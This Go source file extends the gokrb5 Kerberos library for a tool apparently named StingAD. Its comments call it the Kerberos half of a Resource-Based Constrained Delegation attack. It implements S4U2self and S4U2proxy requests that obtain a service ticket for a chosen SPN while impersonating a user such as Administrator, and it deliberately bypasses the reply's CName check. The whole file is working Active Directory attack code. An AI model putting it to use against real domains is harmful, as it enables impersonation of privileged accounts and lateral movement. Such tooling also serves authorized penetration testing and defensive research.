package client

// S4U (MS-SFU) client flows for StingAD: S4U2self followed by S4U2proxy, the
// Kerberos half of a Resource-Based Constrained Delegation attack. Not part of
// upstream gokrb5.

import (
	"github.com/jcmturner/gokrb5/v8/iana/nametype"
	"github.com/jcmturner/gokrb5/v8/messages"
	"github.com/jcmturner/gokrb5/v8/types"
)

// s4uExchange sends a TGS-REQ and decrypts the reply WITHOUT the standard
// CName-equality check: in S4U flows the reply's CName is the impersonated user,
// not the requesting service, so messages.TGSRep.Verify would reject a valid
// reply. A KDC error response is returned as an error by sendToKDC.
func (cl *Client) s4uExchange(req messages.TGSReq, realm string, tgtSessionKey types.EncryptionKey) (messages.TGSRep, error) {
	var rep messages.TGSRep
	b, err := req.Marshal()
	if err != nil {
		return rep, err
	}
	r, err := cl.sendToKDC(b, realm)
	if err != nil {
		return rep, err
	}
	if err = rep.Unmarshal(r); err != nil {
		return rep, err
	}
	if err = rep.DecryptEncPart(tgtSessionKey); err != nil {
		return rep, err
	}
	return rep, nil
}

// GetServiceTicketS4U performs S4U2self + S4U2proxy and returns the final
// S4U2proxy reply — a service ticket for spn issued as `impersonate`. The
// account's TGT (obtained via Login) is used as the evidence credential.
//
// spn is the target service, e.g. "cifs/host.domain.com". impersonate is the
// user to act as, e.g. "Administrator".
func (cl *Client) GetServiceTicketS4U(impersonate, spn string) (messages.TGSRep, error) {
	realm := cl.Credentials.Realm()
	tgt, skey, err := cl.sessionTGT(realm)
	if err != nil {
		return messages.TGSRep{}, err
	}

	// S4U2self: get a ticket to ourselves as the impersonated user.
	selfReq, err := messages.NewTGSReqForS4USelf(cl.Credentials.CName(), realm, cl.Config, tgt, skey, impersonate)
	if err != nil {
		return messages.TGSRep{}, err
	}
	selfRep, err := cl.s4uExchange(selfReq, realm, skey)
	if err != nil {
		return messages.TGSRep{}, err
	}

	// S4U2proxy: present that ticket as evidence to get a ticket to the target
	// SPN as the impersonated user.
	sname := types.NewPrincipalName(nametype.KRB_NT_PRINCIPAL, spn)
	proxyReq, err := messages.NewTGSReqForS4UProxy(cl.Credentials.CName(), realm, cl.Config, tgt, skey, sname, selfRep.Ticket)
	if err != nil {
		return messages.TGSRep{}, err
	}
	return cl.s4uExchange(proxyReq, realm, skey)
}
